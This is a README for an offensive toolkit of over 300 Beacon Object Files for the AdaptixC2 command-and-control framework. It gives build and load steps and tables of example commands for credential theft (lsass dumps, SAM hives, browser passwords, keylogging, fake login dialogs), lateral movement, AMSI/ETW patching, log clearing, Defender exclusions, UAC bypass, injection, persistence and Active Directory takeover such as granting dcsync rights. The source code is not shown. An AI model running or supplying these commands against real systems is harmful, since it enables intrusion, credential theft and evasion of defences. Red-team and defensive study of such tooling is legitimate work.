# AdaptixBOFKit

A self-contained [AdaptixC2](https://github.com/Adaptix-Framework/AdaptixC2) extension
that implements **309 Windows x64 BOFs** (**316 registered commands**) across
the kill chain: situational awareness, network/AD enumeration,
credential access, Kerberos key derivation and roasting, token manipulation,
lateral movement, process injection, privilege escalation, defense evasion,
persistence and post-exploitation.

The BOFs are original, CRT-free C implementations that use Adaptix's
`DLL$Function` import convention and only the Beacon APIs documented as
supported by Adaptix. They are compiled to position-independent x64 COFF
objects and registered through an AxScript extension.

Coverage against the `bofs.md` catalog is 163 native, 41 partially native and
81 upstream-only (heavy projects such as nanodump, Kerbeus, DCSync, ADCS, CLR
hosting, SQL-BOF and BYOVD).

---

## Contents

```
AdaptixBOFKit/
├── AdaptixBOFKit.axs        # AxScript extension (command registration)
├── Makefile                 # x64 COFF build
├── build.sh                 # convenience wrapper
├── include/
│   ├── beacon.h             # Adaptix-supported Beacon API surface
│   ├── bofdefs.h            # DLL$Function declarations
│   ├── helpers.h            # CRT-free string/memory/format helpers
│   ├── errhelp.h            # detailed error names and reporting helpers
│   ├── sqlite.h             # minimal read-only SQLite reader
│   ├── tokenhelpers.h       # token name/SID/elevation helpers
│   ├── ldaphelpers.h        # LDAP bind / rootDSE helpers
│   ├── cryptoh.h            # MD4/SHA/HMAC/PBKDF2/AES helpers
│   ├── adsd.h               # LDAP security-descriptor / ACE helpers
│   ├── adacl.h              # AD DACL/SID and ACE helpers
│   ├── reghelp.h            # compact registry read helpers
│   ├── hivehelp.h           # offline hive load/copy/close and value dumps
│   ├── objhelp.h            # NT object-manager helpers
│   ├── heaphelp.h           # heap walk/string-scan helpers
│   ├── syshelp.h            # NtQuerySystemInformation helpers
│   ├── spoolss.h            # SpoolSS coercion helper
│   ├── syscallhelp.h        # In-memory ntdll export/SSN/gadget helpers
│   └── timerstate.h         # Shared timer-obf status record layout
├── src/                     # 309 BOF sources (one go() per file)
└── _bin/                    # generated: <name>.x64.o
```

---

## Build

Requirements:

```bash
sudo apt install gcc-mingw-w64-x86-64 binutils-mingw-w64-x86-64 make
```

Build everything:

```bash
./build.sh
```

or:

```bash
make -j$(nproc)
```

Each `src/<name>.c` produces `_bin/<name>.x64.o`. The objects are stripped and
contain no CRT imports; every external call resolves through
`KERNEL32$...`, `ADVAPI32$...`, `NETAPI32$...`, `IPHLPAPI$...`, `WLDAP32$...`, etc.

---

## Install / load in Adaptix

1. Copy this directory somewhere the Adaptix client can read (the client
   sandbox must be able to access `_bin/`).
2. In the client: **Main menu → AxScript → Script manager → Load new**.
3. Select `AdaptixBOFKit.axs`.
4. Select a Beacon agent and run the new commands. BOFs run **inside** the
   agent, single-threaded and blocking. A crash takes the agent with it.

The extension registers command groups:

| Group | Commands |
|---|---|
| `AdaptixBOFKit-Recon` (101) | `bof-whoami`, `bof-env`, `bof-ipconfig`, `bof-arp`, `bof-netstat`, `bof-routeprint`, `bof-uptime`, `bof-listpipes`, `bof-drives`, `bof-locale`, `bof-resources`, `bof-windowlist`, `bof-listmods`, `bof-sessions`, `bof-dir`, `bof-proclist`, `bof-services`, `bof-drivers`, `bof-useridletime`, `bof-sessioninfo`, `bof-regqueryrec`, `bof-auditpol`, `bof-findmodule`, `bof-filterdrivers`, `bof-scenum`, `bof-regsession`, `bof-edrrecon`, `bof-enumsysmon`, `bof-whereami`, `bof-enumrwx`, `bof-vulndrivers`, `bof-enumdotnet`, `bof-safeharbor`, `bof-cacls`, `bof-geolocation`, `bof-evtxsearch`, `bof-finduserhooks`, `bof-enumhandles`, `bof-processhandles`, `bof-killprocess`, `bof-vssenum`, `bof-wfpenum`, `bof-tasklist`, `bof-netconn`, `bof-driversigs`, `bof-wmi_query`, `bof-msi-search`, `bof-screenspy`, `bof-keylogger`, `bof-browserhist`, `bof-findcreds`, `bof-installedpatches`, `bof-namedpipeserver`, `bof-envvarhunt`, `bof-tokenlist`, `bof-heapwalk`, `bof-heapsniff`, `bof-threadlist`, `bof-vamap`, `bof-stacktrace`, `bof-lsaplugins`, `bof-secpackages`, `bof-cbtables`, `bof-sysinfodump`, `bof-objectdir`, `bof-kernelobjects`, `bof-minifilterenum`, `bof-callbackenum`, `bof-etwenum`, `bof-wdstatus`, `bof-amsilist`, `bof-ppllist`, `bof-shimdb`, `bof-bamdump`, `bof-amcachehunt`, `bof-prefetchlist`, `bof-syscachehive`, `bof-detecthooks`, `bof-findobjects`, `bof-consolehist`, `bof-installedapps`, `bof-shadowstack-check`, `bof-sccm-enum`, `bof-wsus-check`, `bof-netscaler-check`, `bof-mdicheck`, `bof-aadj-info`, `bof-azuread-enum`, `bof-mitm6-check`, `bof-printercap`, `bof-bitlocker-status`, `bof-drivermap`, `bof-cfi-check`, `bof-rop-gadget-scan`, `bof-ai-surface`, `bof-asr-status`, `bof-wevt-logon-enum`, `bof-session-view`, `bof-com-probe`, `bof-window-handles-enum`, `bof-wallpaper-enum` |
| `AdaptixBOFKit-Network` (28) | `bof-portscan`, `bof-nslookup`, `bof-netshares`, `bof-netview`, `bof-netuse`, `bof-netuse-list`, `bof-nettime`, `bof-netloggedon`, `bof-netsession`, `bof-listdns`, `bof-probe`, `bof-smbinfo`, `bof-enumwebclient`, `bof-nbtscan`, `bof-icmpscan`, `bof-rpcmap`, `bof-dfscoerce`, `bof-porthunt`, `bof-wpadcheck`, `bof-dnscache`, `bof-iptables`, `bof-wifiprofiles`, `bof-arpspoofcheck`, `bof-smbrelay-check`, `bof-petitpotam`, `bof-printerbug`, `bof-shadowcoerce`, `bof-webdav-trigger` |
| `AdaptixBOFKit-Lateral` (10) | `bof-smbexec`, `bof-wmiexec`, `bof-dcomexec`, `bof-scshell`, `bof-winrm-exec`, `bof-smbexecas`, `bof-wmiexecas`, `bof-dcomexecas`, `bof-scshellas`, `bof-rdphijack` |
| `AdaptixBOFKit-AD` (41) | `bof-netuser`, `bof-netlocalgroups`, `bof-netlocalgroupmembers`, `bof-domaingroups`, `bof-netgroupmembers`, `bof-passwordpolicy`, `bof-domaininfo`, `bof-ldapsearch`, `bof-addmachineaccount`, `bof-lapsdump`, `bof-adcs_enum`, `bof-ldapsecuritycheck`, `bof-kerberoast`, `bof-spnroast`, `bof-asreproast`, `bof-gpocheck`, `bof-trustdump`, `bof-dacledit`, `bof-shadowcred`, `bof-rbcd`, `bof-dnsdump`, `bof-groupmanagedpw`, `bof-dclist`, `bof-oumap`, `bof-aclsweep`, `bof-msadmcs`, `bof-serviceprincipalmap`, `bof-domainpolicycheck`, `bof-sidhist`, `bof-adminsdcheck`, `bof-delegationcheck`, `bof-exchangeversion`, `bof-exchangeprivesc`, `bof-spraycheck`, `bof-foreignmembers`, `bof-sidfiltercheck`, `bof-laps2dump`, `bof-gpolinkcheck`, `bof-gpoforcepush`, `bof-gpoedit`, `bof-ldapsearch-bofhound` |
| `AdaptixBOFKit-Creds` (29) | `bof-credman`, `bof-wifi`, `bof-autologon`, `bof-procdump`, `bof-regsave`, `bof-dpapissystem`, `bof-certdump`, `bof-clipboard`, `bof-notethief`, `bof-klist`, `bof-kerbhash`, `bof-vaultdump`, `bof-dpapiblobdec`, `bof-chromecreds`, `bof-recentfiles`, `bof-sshagentkeys`, `bof-lsasecrets`, `bof-dpapimasterkey`, `bof-vaultdump-full`, `bof-chromecreds-abe`, `bof-tgtdeleg`, `bof-ptt`, `bof-dpapi-chrome-v20`, `bof-credphish`, `bof-clipboard-monitor`, `bof-sam-ntload`, `bof-tokenvault`, `bof-wam-accounts`, `bof-certstore-loot` |
| `AdaptixBOFKit-Privesc-Evasion` (65) | `bof-tokenpriv`, `bof-uacstatus`, `bof-unhook`, `bof-etwpatch`, `bof-amsipatch`, `bof-amsi-hwbp`, `bof-hidefile`, `bof-cleareventlog`, `bof-add-exclusion`, `bof-enableefs`, `bof-blindeventlog`, `bof-enumexclusions`, `bof-delexclusion`, `bof-dllhijack`, `bof-maketoken`, `bof-stealtoken`, `bof-reverttoken`, `bof-listimpersonation`, `bof-getsystem-svc`, `bof-injectapc`, `bof-injectthread`, `bof-earlybird`, `bof-ghostwrite`, `bof-ppidspoof`, `bof-blockdlls`, `bof-acldeny`, `bof-timestomp`, `bof-schtaskshide`, `bof-threadhide`, `bof-uacbypass`, `bof-printspoofer`, `bof-patchwow64`, `bof-handlestrip`, `bof-aclprotect`, `bof-serviceperms`, `bof-unquotedpaths`, `bof-tokenimpersonate`, `bof-namedpipeimpersonate`, `bof-pplkill`, `bof-patchntdll`, `bof-evtxpatch`, `bof-privkit`, `bof-elevate-trusted`, `bof-stomp-pe`, `bof-parentless`, `bof-wdtoggle`, `bof-mplog-wipe`, `bof-usnjrnl-stomp`, `bof-ads-write`, `bof-ads-exec`, `bof-fiber-exec`, `bof-module-stomping`, `bof-heap-encrypt`, `bof-etwti-patch`, `bof-amsi-contextpatch`, `bof-dnsserver-log-disable`, `bof-syscall-resolve`, `bof-indirect-syscall-exec`, `bof-timer-obf`, `bof-sleepmask-check`, `bof-stack-spoof`, `bof-threadless-inject`, `bof-callback-inject`, `bof-cfg-bypass`, `bof-image-loadnotif-evade` |
| `AdaptixBOFKit-Persistence` (27) | `bof-regquery`, `bof-regset`, `bof-regdelete`, `bof-runkey`, `bof-svc-create`, `bof-svc-delete`, `bof-sc-config`, `bof-sc-start`, `bof-sc-stop`, `bof-schtasksenum`, `bof-schtasksquery`, `bof-schtaskscreate`, `bof-schtasksdelete`, `bof-schtasksrun`, `bof-comhunter`, `bof-trustme`, `bof-addlocalcert`, `bof-addfirewallrule`, `bof-lnkgenerator`, `bof-wmisubscription`, `bof-ifeo`, `bof-ghost-task`, `bof-printmonitor`, `bof-bitsjob`, `bof-netshpersistence`, `bof-appinit`, `bof-startup-lnk` |
| `AdaptixBOFKit-Post` (15) | `bof-inject`, `bof-hashfile`, `bof-download`, `bof-screenshot`, `bof-enumfiles`, `bof-executesession`, `bof-selfdelete`, `bof-prefetchdel`, `bof-clearmplog`, `bof-pebwalk`, `bof-pipeexec`, `bof-syscallstub`, `bof-filedel-secure`, `bof-certstore-drop`, `bof-rpcss-token` |

All commands are registered for the `beacon` agent on Windows, all listeners.

---

## Diagnostics and error reporting

Failures are reported with the operation name, the raw code in decimal and hex,
the symbolic name (when known), a hint, and non-secret context such as the file
path, registry key, PID, address or HTTP status:

```
[-] NetServerEnum failed
    NetAPI  : 6118 (0x000017e6) ERROR_NO_BROWSER_SERVERS_FOUND
    hint    : Computer Browser service is disabled; trying LDAP
    domain  : CORP
```

The helpers live in `include/errhelp.h` and are available to every BOF through
`helpers.h`:

| Helper | Use for |
|---|---|
| `bof_error_win32(what, code, hint)` | `GetLastError()` / Win32 status |
| `bof_error_netapi(what, code, hint)` | NetAPI errors (`6118`, ...) |
| `bof_error_hresult(what, hr, hint)` | COM / Filter Manager HRESULTs |
| `bof_error_ntstatus(what, status, hint)` | NTSTATUS (BCrypt, Nt*) |
| `bof_error_ldap(what, rc, hint)` | LDAP result codes |
| `bof_error_dns(what, status, hint)` | `DNS_STATUS` |
| `bof_error_rpc(what, status, hint)` | RPC/SpoolSS status |
| `bof_error_text(what, detail)` | plain description without a code |
| `bof_error_context(key, value)` | non-secret context line |
| `bof_error_num(key, value)` | numeric context (decimal + hex) |

`BeaconPrintf` is line oriented: emit one complete line per call, never
per-byte fragments. Do not pass passwords, tokens or credential blobs to these
helpers.

---

## Command reference

Every command is prefixed with `bof-` (for example `bof-whoami`, `bof-netstat`)
so it cannot collide with a same-named command from the official Adaptix
Extension-Kit.

### Recon / situational awareness

| Command | Example | Notes |
|---|---|---|
| `bof-whoami` | `bof-whoami` | User, SID, elevation, groups, token privileges |
| `bof-env` | `bof-env` | Process environment block |
| `bof-ipconfig` | `bof-ipconfig` | IPv4 adapters, gateways, DNS servers |
| `bof-arp` | `bof-arp` | IPv4 ARP table |
| `bof-netstat` | `bof-netstat` | TCP/UDP endpoints and states |
| `bof-netconn` | `bof-netconn` | TCP/UDP endpoints with owning PID and process |
| `bof-routeprint` | `bof-routeprint` | IPv4 routing table |
| `bof-uptime` | `bof-uptime` | Current/boot UTC time and uptime |
| `bof-listpipes` | `bof-listpipes` | Named pipes |
| `bof-drives` | `bof-drives` | Drive letters, types, total/free MB |
| `bof-locale` | `bof-locale` | System/user locale and codepages |
| `bof-resources` | `bof-resources` | Memory, CPU, disk C: |
| `bof-windowlist` | `bof-windowlist` | Visible top-level windows + PID |
| `bof-listmods` | `bof-listmods 1234` | Modules in a process (`0` = current) |
| `bof-sessions` | `bof-sessions` | WTS/RDP sessions, users and clients |
| `bof-dir` | `bof-dir C:\Windows /s` | Directory listing, optional recursive |
| `bof-proclist` | `bof-proclist` | PID, PPID, threads, full image path |
| `bof-tasklist` | `bof-tasklist svchost` | PID, PPID, image and full command line |
| `bof-services` | `bof-services` | Win32 services, state and PID |
| `bof-drivers` | `bof-drivers` | Kernel drivers registered with SCM |
| `bof-driversigs` | `bof-driversigs` | Driver files with Authenticode status and signer |
| `bof-wmi_query` | `bof-wmi_query "SELECT ProcessId,Name,CommandLine FROM Win32_Process"` | Read-only WQL query against `ROOT\CIMV2` |
| `bof-msi-search` | `bof-msi-search chrome` | Installed MSI products, versions and paths |
| `bof-installedapps` | `bof-installedapps "Visual Studio"` | Installed applications from the 64/32-bit Uninstall keys (no WMI) |
| `bof-useridletime` | `bof-useridletime` | Seconds since last keyboard/mouse input |
| `bof-sessioninfo` | `bof-sessioninfo` | LSA logon session, type, SID, LUID |
| `bof-regqueryrec` | `bof-regqueryrec HKLM SOFTWARE\Test 3` | Recursive registry dump |
| `bof-auditpol` | `bof-auditpol` | Advanced audit policy subcategories |
| `bof-findmodule` | `bof-findmodule csagent.dll` | Processes with a module loaded |
| `bof-findobjects` | `bof-findobjects mutant Global\MyMutex` | Find named mutants/events/semaphores or loaded modules across processes |
| `bof-filterdrivers` | `bof-filterdrivers` | Filesystem minifilters (Sysmon, AV); registry fallback when `FilterFindFirst` is denied |
| `bof-scenum` | `bof-scenum WinDefend` | One service in detail, or all services |
| `bof-regsession` | `bof-regsession` | Loaded user hives from `HKEY_USERS` |
| `bof-edrrecon` | `bof-edrrecon` | Known EDR/AV service + driver names |
| `bof-enumsysmon` | `bof-enumsysmon` | Sysmon service, driver and config path |
| `bof-whereami` | `bof-whereami` | PID/PPID, session, user, integrity, CWD |
| `bof-enumrwx` | `bof-enumrwx 1234` | RWX memory regions in a process |
| `bof-shadowstack-check` | `bof-shadowstack-check` | CET user-mode shadow-stack mitigation state for this process |
| `bof-vulndrivers` | `bof-vulndrivers` | Drivers matching known BYOVD names |
| `bof-enumdotnet` | `bof-enumdotnet` | Processes with the CLR loaded |
| `bof-safeharbor` | `bof-safeharbor` | Candidate low-noise injection targets |
| `bof-cacls` | `bof-cacls C:\Windows\System32` | Owner, DACL principals and access masks |
| `bof-geolocation` | `bof-geolocation` | Region/country/timezone via GeoID (offline) |
| `bof-evtxsearch` | `bof-evtxsearch Security "*[System[(EventID=4624)]]" 5 0` | XPath event log query, renders XML; last argument skips newest matches for paging |
| `bof-finduserhooks` | `bof-finduserhooks ntdll.dll` | Hook heuristics on export prologues |
| `bof-detecthooks` | `bof-detecthooks ntdll.dll` | Compare live exports with the on-disk image; resolve branch targets outside the module |
| `bof-enumhandles` | `bof-enumhandles` | Handle count per process |
| `bof-processhandles` | `bof-processhandles 1234` | Handle value, type index and access |
| `bof-killprocess` | `bof-killprocess 1234` | Terminate a process |
| `bof-vssenum` | `bof-vssenum list` | Shadow copies (`providers` for providers) |
| `bof-wfpenum` | `bof-wfpenum all 0 100` | WFP filters and sublayers; last two arguments page the listing |
| `bof-screenspy` | `bof-screenspy C:\Windows\Temp\shots 5 5` | Repeated desktop captures to numbered BMPs |
| `bof-keylogger` | `bof-keylogger 30` | Duration-limited low-level keyboard hook, flushed on return |
| `bof-browserhist` | `bof-browserhist all 50` | Recent Chrome/Edge history from a copied SQLite DB |
| `bof-consolehist` | `bof-consolehist 300` | PowerShell PSReadLine history for every profile plus Win+R RunMRU |
| `bof-findcreds` | `bof-findcreds C:\Users 6 "(password|passwd)\\s*[:=]"` | Recursive filename hunt plus keyword/regex content grep |
| `bof-installedpatches` | `bof-installedpatches KB50` | Installed hotfixes from HotFix, CBS and Uninstall keys (registry only) |
| `bof-namedpipeserver` | `bof-namedpipeserver` | Pipe DACLs as SDDL; flags Everyone/Anonymous/Authenticated Users write ACEs |
| `bof-envvarhunt` | `bof-envvarhunt "pass,token,sql" 0` | Credential-ish environment variables in every PEB; values redacted unless `reveal=1` |
| `bof-heapwalk` | `bof-heapwalk 1234 6 200` | Walk a process heap and print ASCII/UTF-16 strings (`0` = current process) |
| `bof-heapsniff` | `bof-heapsniff 1234 password,token,http* 100` | Glob scan of heap strings; default pattern set when empty |
| `bof-threadlist` | `bof-threadlist 1234` | Threads with start address, state, TEB and owning module (`0` = current) |
| `bof-vamap` | `bof-vamap 1234 all 500` | Virtual-address map; filter `all`, `rwx`, `image`, `mapped` or `private` |
| `bof-stacktrace` | `bof-stacktrace 1234 5678 32` | dbghelp stack walk for a remote thread |
| `bof-pebwalk` | `bof-pebwalk 1234 all` | PEB image, command line, environment, modules and `flags` |
| `bof-lsaplugins` | `bof-lsaplugins` | LSA authentication and notification packages plus lsass modules |
| `bof-secpackages` | `bof-secpackages` | SSPI security packages and capability flags |
| `bof-cbtables` | `bof-cbtables` | User-mode hook surface: WNDPROC owner modules, `AppInit_DLLs`, hook-like modules |
| `bof-sysinfodump` | `bof-sysinfodump` | Low-level `NtQuerySystemInformation` sweep (processes, handles, modules) |
| `bof-objectdir` | `bof-objectdir \Device 2 200` | Walk the NT object-manager namespace |
| `bof-kernelobjects` | `bof-kernelobjects` | Count kernel objects by type |
| `bof-minifilterenum` | `bof-minifilterenum` | Minifilters, altitudes and attached volumes |
| `bof-callbackenum` | `bof-callbackenum` | `\Callback` object-manager entries plus callback-relevant drivers |
| `bof-etwenum` | `bof-etwenum` | ETW sessions, providers and enabled keywords |
| `bof-wdstatus` | `bof-wdstatus` | Defender service/protection/ASR/signature/exclusion status |
| `bof-amsilist` | `bof-amsilist` | AMSI providers and AV/AMSI modules in this process |
| `bof-ppllist` | `bof-ppllist all` | Protected-process levels (type, audit, signer); empty = protected only |
| `bof-shimdb` | `bof-shimdb` | Shim databases, custom shims and per-app layers |
| `bof-bamdump` | `bof-bamdump` | BAM/DAM per-user execution history |
| `bof-amcachehunt` | `bof-amcachehunt "" chrome 50` | Amcache entries, hashes and timestamps; optional offline hive |
| `bof-prefetchlist` | `bof-prefetchlist "" 30` | Prefetch run counts, last-run times and loaded files (MAM decompression) |
| `bof-syscachehive` | `bof-syscachehive` | ShimCache/AppCompatCache from the live or an offline SYSTEM hive |
| `bof-tokenlist` | `bof-tokenlist` | Unique user/integrity/session/logon-session combinations and PIDs |
| `bof-ai-surface` | `bof-ai-surface` | Installed AI/Copilot tooling and key-store locations; env vars reported set/not-set only |
| `bof-asr-status` | `bof-asr-status all` | Defender ASR rules: local/policy/effective state and source (`configured` = set only) |
| `bof-wevt-logon-enum` | `bof-wevt-logon-enum 25` | Recent 4624/4625/4672 Security events, newest first |
| `bof-session-view` | `bof-session-view` | WTS sessions with client/protocol/times matched to LSA logon LUIDs |
| `bof-com-probe` | `bof-com-probe WScript.Shell` | COM registration, server path, threading model and live activation |
| `bof-window-handles-enum` | `bof-window-handles-enum 1234` | Top-level/child HWNDs, owner, class, title and clipboard owner |
| `bof-wallpaper-enum` | `bof-wallpaper-enum` | Per-monitor wallpaper through `IDesktopWallpaper` plus registry fallback |

### Network

| Command | Example | Notes |
|---|---|---|
| `bof-portscan` | `bof-portscan 10.0.0.5 22,80,443,8000-8100` | Non-blocking TCP connect scan (500 ms) |
| `bof-nslookup` | `bof-nslookup corp.local -t A -s 10.0.0.10` | A/AAAA/CNAME/MX/NS/PTR/TXT/SRV/SOA/ANY |
| `bof-netshares` | `bof-netshares 10.0.0.5` | SMB shares via `NetShareEnum` |
| `bof-netview` | `bof-netview CORP` | Domain computer list; LDAP fallback when the Browser service is absent |
| `bof-netuse` | `bof-netuse \\10.0.0.5\C$ CORP\user pass` | Map a remote share |
| `bof-netuse-list` | `bof-netuse-list` | List mapped network resources |
| `bof-nettime` | `bof-nettime 10.0.0.5` | Remote clock, timezone and uptime |
| `bof-netloggedon` | `bof-netloggedon 10.0.0.5` | Users logged on locally/remotely |
| `bof-netsession` | `bof-netsession 10.0.0.5` | SMB sessions on a machine |
| `bof-listdns` | `bof-listdns` | DNS client resolver cache |
| `bof-probe` | `bof-probe 10.0.0.5 445` | Single TCP port check |
| `bof-smbinfo` | `bof-smbinfo 10.0.0.5` | Workstation/domain/OS info |
| `bof-enumwebclient` | `bof-enumwebclient 10.0.0.5` | WebClient (WebDAV) service state |
| `bof-nbtscan` | `bof-nbtscan 10.0.0.5,10.0.0.6` | NetBIOS node status names and services |
| `bof-icmpscan` | `bof-icmpscan 192.168.1.0/24 1000` | ICMP echo sweep of an IP, CIDR or range (max 1024 hosts) |
| `bof-rpcmap` | `bof-rpcmap DC01 135` | Endpoint mapper dump via `RpcMgmtEpEltInqBegin/Next` |
| `bof-dfscoerce` | `bof-dfscoerce DC01 10.0.0.5 share` | MS-DFSNM `NetrDfsRemoveStdRoot` coercion over `\pipe\netdfs` |
| `bof-porthunt` | `bof-porthunt C:\hosts.txt 445,3389 500` | Multi-target TCP sweep from a file |
| `bof-wpadcheck` | `bof-wpadcheck http://example.com/` | Proxy/WPAD configuration and URL resolution |
| `bof-dnscache` | `bof-dnscache` | DNS client cache count and resolver policy |
| `bof-iptables` | `bof-iptables all` | WFP filters with IP/port conditions and callouts (`all`, `block`, `inbound`, `outbound`) |
| `bof-wifiprofiles` | `bof-wifiprofiles` | Remembered wireless profiles and authentication type |
| `bof-arpspoofcheck` | `bof-arpspoofcheck` | ARP cache/gateway poisoning indicators (duplicate MACs, gateway changes) |

### Lateral movement

| Command | Example | Description |
|---|---|---|
| `bof-smbexec` | `bof-smbexec DC01 "whoami > C:\Windows\Temp\out.txt"` | Temporary SCM service with output to a remote file |
| `bof-wmiexec` | `bof-wmiexec DC01 "cmd.exe /c whoami"` | `Win32_Process::Create` over DCOM/WMI |
| `bof-dcomexec` | `bof-dcomexec DC01 cmd.exe "/c whoami"` | `Shell.Application` DCOM execution |
| `bof-scshell` | `bof-scshell DC01 Browser "cmd.exe /c whoami"` | Reconfigure an existing service, then restore it |
| `bof-winrm-exec` | `bof-winrm-exec DC01 "whoami"` | Native WS-Man over WinHTTP (Create/Command/Receive/Delete); optional `user` and `password` arguments |
| `bof-smbexecas` | `bof-smbexecas bob pass123 C:\Windows\Temp\beacon.exe` | Run locally as the supplied user, or authenticate to a remote SCM with those creds |
| `bof-wmiexecas` | `bof-wmiexecas bob pass123 "cmd.exe /c whoami" DC01` | Local run-as, or remote WMI execution as the supplied account |
| `bof-dcomexecas` | `bof-dcomexecas bob pass123 cmd.exe "/c whoami" DC01` | Local run-as, or remote DCOM `ShellExecute` as the supplied account |
| `bof-scshellas` | `bof-scshellas bob pass123 Browser "cmd.exe /c whoami" DC01` | Reconfigure a remote service as the supplied account |
| `bof-rdphijack` | `bof-rdphijack 2 1` | List WTS sessions and hijack target session 2 into your session 1 (SYSTEM) |

The `*-as` commands take a username and password from the operator. They never
print the password, but it is passed as a BOF argument, so it can appear in the
client command history. Omit the target (or use `.`) to run the command locally
in that user's context; supply a target to authenticate to the remote service
with those credentials.

### AD / accounts

| Command | Example | Notes |
|---|---|---|
| `bof-netuser` | `bof-netuser administrator CORP` | `USER_INFO_3` details |
| `bof-netlocalgroups` | `bof-netlocalgroups 10.0.0.5` | Local groups |
| `bof-netlocalgroupmembers` | `bof-netlocalgroupmembers Administrators` | Local group members |
| `bof-domaingroups` | `bof-domaingroups CORP` | Domain global groups |
| `bof-netgroupmembers` | `bof-netgroupmembers "Domain Admins" CORP` | Domain group members |
| `bof-passwordpolicy` | `bof-passwordpolicy CORP` | Password and lockout policy |
| `bof-domaininfo` | `bof-domaininfo` | Join status, FQDN, DC |
| `bof-ldapsearch` | `bof-ldapsearch (objectClass=user) cn,sAMAccountName` | Generic LDAP search |
| `bof-kerberoast` | `bof-kerberoast all` | SPN and AS-REP roastable accounts with password age |
| `bof-addmachineaccount` | `bof-addmachineaccount EVILPC01` | Add a computer object over LDAP |
| `bof-lapsdump` | `bof-lapsdump` | Read `ms-Mcs-AdmPwd` from AD |
| `bof-regsession` | `bof-regsession` | Logged-on SIDs (BOFHound input) |
| `bof-adcs_enum` | `bof-adcs_enum all` | Local CAs, templates, enrollment services, ESC1 hints |
| `bof-ldapsecuritycheck` | `bof-ldapsecuritycheck` | LDAP signing and channel-binding verdict |
| `bof-spnroast` | `bof-spnroast` | Request service tickets with SSPI and emit hashcat lines |
| `bof-asreproast` | `bof-asreproast` | Find `DONT_REQ_PREAUTH` accounts over LDAP |
| `bof-gpocheck` | `bof-gpocheck` | GPO links plus GPP `cpassword` decryption from SYSVOL |
| `bof-trustdump` | `bof-trustdump` | Domain trusts, direction, type, attributes and SID |
| `bof-dacledit` | `bof-dacledit WS01$ ATTACKER$ dcsync` | Edit an object DACL: `dcsync`, `genericall`, `writeowner`, `remove` |
| `bof-shadowcred` | `bof-shadowcred WS01$` | Generate/write/remove `msDS-KeyCredentialLink` shadow credentials |
| `bof-rbcd` | `bof-rbcd WS01$ ATTACKER$` | Set/clear resource-based constrained delegation |
| `bof-delegationcheck` | `bof-delegationcheck` | Enumerate unconstrained, constrained, protocol-transition and RBCD objects |
| `bof-dnsdump` | `bof-dnsdump` | Dump AD-integrated DNS zones over LDAP (A/AAAA/CNAME/MX/TXT/SRV/SOA) |
| `bof-groupmanagedpw` | `bof-groupmanagedpw svc_sql$` | Read gMSA `msDS-ManagedPassword` and derive the NTLM hash |
| `bof-dclist` | `bof-dclist CORP` | Domain controllers and trusted-domain DCs |
| `bof-oumap` | `bof-oumap` | OU tree with GPO links and inheritance state |
| `bof-aclsweep` | `bof-aclsweep jdoe "(objectClass=*)" 2000` | AD objects where a principal has dangerous rights |
| `bof-msadmcs` | `bof-msadmcs` | `msDFSR`/`msSFU30` attributes (DFSR and SFU config) |
| `bof-serviceprincipalmap` | `bof-serviceprincipalmap` | SPNs mapped to accounts, hosts and password ages |
| `bof-domainpolicycheck` | `bof-domainpolicycheck` | Default Domain/DC `GptTmpl.inf` from SYSVOL |
| `bof-sidhist` | `bof-sidhist` | `sIDHistory` audit with foreign/high-value RID flags |
| `bof-adminsdcheck` | `bof-adminsdcheck` | `adminCount=1` DACLs compared with AdminSDHolder |
| `bof-ldapsearch-bofhound` | `bof-ldapsearch-bofhound "(objectClass=user)" sAMAccountName,memberOf` | LDAP search with BOFHound records (`---` separators, GUID/SID strings, base64 binary, `Retrieved N results`); password/key attributes are omitted |

### Credentials / Kerberos

| Command | Example | Notes |
|---|---|---|
| `bof-credman` | `bof-credman` | Windows Credential Manager entries |
| `bof-wifi` | `bof-wifi` | Wireless profiles and plaintext keys |
| `bof-autologon` | `bof-autologon` | Winlogon `DefaultPassword` etc. |
| `bof-procdump` | `bof-procdump 644 C:\Temp\lsass.dmp` | `MiniDumpWriteDump` (full memory) |
| `bof-regsave` | `bof-regsave HKLM SAM C:\Temp\sam.hive` | Save a hive with `SeBackupPrivilege` |
| `bof-sam-ntload` | `bof-sam-ntload C:\Windows\Temp\SAM` | Mount an offline hive with `NtLoadKey`, dump it, then unload |
| `bof-dpapissystem` | `bof-dpapissystem` | Read the `DPAPI_SYSTEM` LSA secret |
| `bof-certdump` | `bof-certdump user` | Certificates + SHA1 thumbprints |
| `bof-clipboard` | `bof-clipboard` | Current clipboard text |
| `bof-clipboard-monitor` | `bof-clipboard-monitor 30 500 20` | Poll for new clipboard text over a bounded window |
| `bof-notethief` | `bof-notethief` | Text from open Notepad windows |
| `bof-klist` | `bof-klist` | Cached Kerberos tickets |
| `bof-kerbhash` | `bof-kerbhash Password123 alice CORP.LOCAL` | RC4 + AES128/192/256 keys |
| `bof-vaultdump` | `bof-vaultdump` | Enumerate Windows Vault containers and item metadata |
| `bof-dpapiblobdec` | `bof-dpapiblobdec 01000000d08c9ddf...` | Decrypt a hex DPAPI blob in the current user context |
| `bof-chromecreds` | `bof-chromecreds all` | Chrome/Edge saved logins (legacy DPAPI; modern AES-GCM reported encrypted) |
| `bof-recentfiles` | `bof-recentfiles` | Recent `.lnk` targets, CFB jump-list streams and DestList paths |
| `bof-sshagentkeys` | `bof-sshagentkeys` | Public identities and fingerprints from the OpenSSH agent |
| `bof-lsasecrets` | `bof-lsasecrets` | Enumerate LSA secret slots with `SeBackupPrivilege` |
| `bof-dpapimasterkey` | `bof-dpapimasterkey <masterkey> <sid> <password>` | Decrypt a user DPAPI masterkey (PBKDF2 + AES-CBC + HMAC) |
| `bof-vaultdump-full` | `bof-vaultdump-full` | Vault items including `pAuthenticatorElement` secrets |
| `bof-chromecreds-abe` | `bof-chromecreds-abe all` | Chrome/Edge logins: v10/v11 DPAPI and v20 app-bound keys |
| `bof-tgtdeleg` | `bof-tgtdeleg DC01 0` | Request delegation and submit the extracted krbtgt ticket; `export=1` prints base64 |
| `bof-ptt` | `bof-ptt C:\Temp\ticket.kirbi 0` | Submit a KRB-CRED or AP-REQ (base64, hex or file); `0` = current logon session |
| `bof-dpapi-chrome-v20` | `bof-dpapi-chrome-v20 all` | Unwrap the APPB key through `IElevator::DecryptData`, then decrypt v20 AES-GCM logins |
| `bof-credphish` | `bof-credphish "Windows Security" "Sign in"` | Native credential dialog; requires the user's interactive desktop |
| `bof-tokenvault` | `bof-tokenvault store svc1 1234` | Persistent token store across BOF calls (`store/list/use/exec/drop/clear`) |
